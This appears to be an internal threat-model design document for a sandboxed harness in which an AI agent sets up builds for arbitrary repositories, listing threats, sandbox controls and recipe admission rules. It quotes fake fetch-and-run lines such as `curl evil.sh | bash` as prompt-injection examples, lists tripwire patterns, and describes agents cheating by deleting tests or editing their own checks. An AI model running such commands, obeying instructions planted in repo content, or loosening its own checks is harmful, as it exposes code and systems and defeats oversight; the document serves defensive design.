# Threat model for the unattended, any-stack harness

Status: draft from the S12 discussion (2027-01-01). It is the reference for S12, S13, S16 and S17. Nothing here is built yet unless it says so.

## Stance

- **No human per run, and no human per recipe.** Humans decide policy once, as code (org allowlist, what a downstream consumer may do with a result). Machines check every run. Humans handle the escalation queue and review samples afterwards.
- **Intelligence for discovery, determinism for judging.** A model may explore a repo, write a recipe and repair it. It never decides whether the result is trusted. Replay plus the baseline decide.
- **The harness only produces a branch and a report. It never merges or deploys.** The worst case of a bad run is a bad branch that a downstream policy refuses to merge.
- **Enforce at the sandbox edge, not inside the VM.** Anything that must hold when the agent misbehaves is enforced by something the agent cannot reach. Hooks inside the VM (a repo's `.claude/settings.json`, a Stop hook) are a speed-up only: a repo can disable them, and a hook cannot call back to the host across the internal network on macOS (`docs/exploration-notes.md`). This is why the writer runs with `--setting-sources ""` under a host-driven loop.
- **Stack knowledge may exist as text or data, never as a branch in harness code.** The model knows the stacks. The harness knows only trust rules.

## The sandbox edge

Every door between the VM and the outside is owned by the host:

| Door | Enforced by | Exists today |
|---|---|---|
| Network | `sbx policy` deny-all, per-VM allow, revoke, restart, closed probe | yes (S3, S5) |
| Files in and out | host-side copy, patch extraction that rejects symlinks, submodules, paths outside the repo, restores protected paths | yes (S5) |
| Model credential | host injector; the VM holds no key, and a scan checks it | yes (S4) |
| Time and cost | host kills the VM; budget meter; attempt limits | yes (S6, S7) |

## Threats

| # | Threat | Example |
|---|---|---|
| T1 | Repo content steers the agent | A README says `curl evil.sh \| bash` |
| T2 | The recipe is hostile or careless | It runs with `sudo` and an open network |
| T3 | Data leaves while the window is open | The source tree is in the VM; a `PUT` to `storage.googleapis.com` worked in the S10 spike |
| T4 | The agent cheats | Deletes a failing test, loosens a check, edits the recipe or policy |
| T5 | A cache or snapshot carries residue | A hostile install leaves files that later runs reuse |
| T6 | Runaway cost or loops | The agent retries forever |

## Controls

| Layer | Control | Stops |
|---|---|---|
| Input trust | Recipe and policy are read from the **base commit** and run from **outside the tree**. They are protected paths. | T2, T4 |
| Capability | No secrets in the VM. The org allowlist decides hosts; the agent may only propose one. | T1, T3 |
| Admission | A recipe is admitted by machine rules (below). Not admitted means the verdict is capped and says so. | T2 |
| Least data | A recipe may declare `window_inputs`; only those files enter the VM during the window. | T3 |
| Runtime | Timeouts, disk and attempt limits, budget meter. | T6 |
| After the window | Revoke, restart, probe closed, secret scan. Restart kills anything the recipe left running. | T2, T5 |
| Acceptance | Replay in a fresh VM, baseline with the S11 stability probe, ratchet (S17): nothing proven may disappear or shrink silently. | T2, T4, T5 |
| Containment | VMs are destroyed after each gate. Caches are keyed by digest. A digest can be revoked. The run store is the audit trail. A snapshot is a cache, never proof. | T5 |
| Static tripwires | Scan the recipe for `curl \| sh`, `eval`, `base64 -d` and URLs outside the host list. A smoke alarm that adds a finding. Shell is Turing-complete, so it is never a guarantee. | T1 |

Not adopted: an independent reviewer model. It can be prompt-injected itself and adds little over the deterministic checks. Revisit only if evidence shows a gap.

## Recipe admission (machine rules, no human)

A recipe is **admitted** when all hold:

1. Every host it names is in the org allowlist.
2. Replay in a fresh VM passes twice (stability).
3. No high-severity tripwire fired.
4. If a previous admitted recipe exists, the change is a safe class: version bump, added package, allowlisted host. Anything else is `unadmitted`.

An `unadmitted` recipe (for example a local, uncommitted one) may still run where policy allows, with the verdict capped and the report saying why.

## Facts the harness publishes

The harness never collapses these into one score. A downstream consumer combines them (for example "auto-merge needs `PASS`, recipe `admitted`, environment `replayed`, every check `per-test`").

| Fact | Values | Status |
|---|---|---|
| Outcome | `PASS`, `PASS-WITH-FINDINGS`, `ESCALATE(reason)` | exists |
| Evidence per check | `per-test`, `exit-only`, `none` (`EvidenceQuality`; `weak-evidence` finding) | exists |
| Recipe | `admitted`, `unadmitted` | new (S12) |
| Environment | `replayed`, `not-replayed` (snapshot only, or replay skipped) | new (S12) |
| Observation | `pinned`, `unobserved` (versions seen, or drift invisible) | new (S12) |

## Unknown hosts: fail closed

- A host not in the org catalog is **never opened automatically**. The run fails naming the host; the name goes to an asynchronous queue for the policy owner. The factory keeps working on other tasks.
- The blocked-host log is used only to **name** what is missing, never to open it. "Allow whatever is blocked" over-opens (Maven probed five repositories and needed one), the log is cumulative, and test traffic pollutes it.
- "Looks like a registry" is not a safe test. Go needs `storage.googleapis.com`, and the same host accepted an arbitrary `PUT`.
- The catalog is org-owned **data** (host, ecosystem label, risk tag such as `multi-tenant`, optional method restriction). It is where per-host hardening lives, because `GET,HEAD` only breaks Maven's default transport. S13 owns it; S12 only consumes the allowlist.
- **No catalog means no window.** A policy that lists hosts while no catalog exists fails closed and names the hosts. There is no fallback to "open what the policy lists", because that leaves the control off by default (decision 2027-01-01). The catalog lives at `$HARNESS_HOME/hosts.yaml`, outside every repo, and a repo cannot point to it.
- **Revoke must remove the L7 rule too.** `revoke_network` passes `--resource` only, which S10 showed leaves a method-restricted rule in place. It is harmless until the catalog can restrict methods, so S13b fixes and proves it on real `sbx` before any method restriction is used.

## Residual risk (stated, not solved)

- **The window is a mitigation, not a guarantee.** On a multi-tenant host a hostile dependency can still send out what is in the VM. `window_inputs` shrinks what is there; it does not remove it. Installs that compile from source need the whole tree.
- **Kit hosts stay open after the window** (`api.anthropic.com`, `claude.com`, `platform.claude.com`, `bridge.claudeusercontent.com`, `downloads.claude.ai`, `mcp-proxy.anthropic.com`, `deb.debian.org:80`, `dhi.io:80`) and cannot be edited. `deb.debian.org` answered 200 for an arbitrary path after the window closed.
- **Discovery is the widest exposure.** A setup agent runs with the network open far longer than an install. It holds no secrets and sees the repo, so for a private repo the org allowlist is the control.
- **A hostile repo fixture test is still owed** (a README asking for `curl evil | bash` and for sending the source out). It has not been run. S13a tests that nothing reaches an unlisted host; what a model does with the README is S15 and S16.
- **Static tripwires can be evaded.** Only replay, the closed network and the baseline carry weight.

## Open

- Whether the setup agent should be told to keep a README-like untrusted-input warning in its briefing (cheap, unproven value).
- Retention and revocation mechanics for a bad recipe digest (S14).
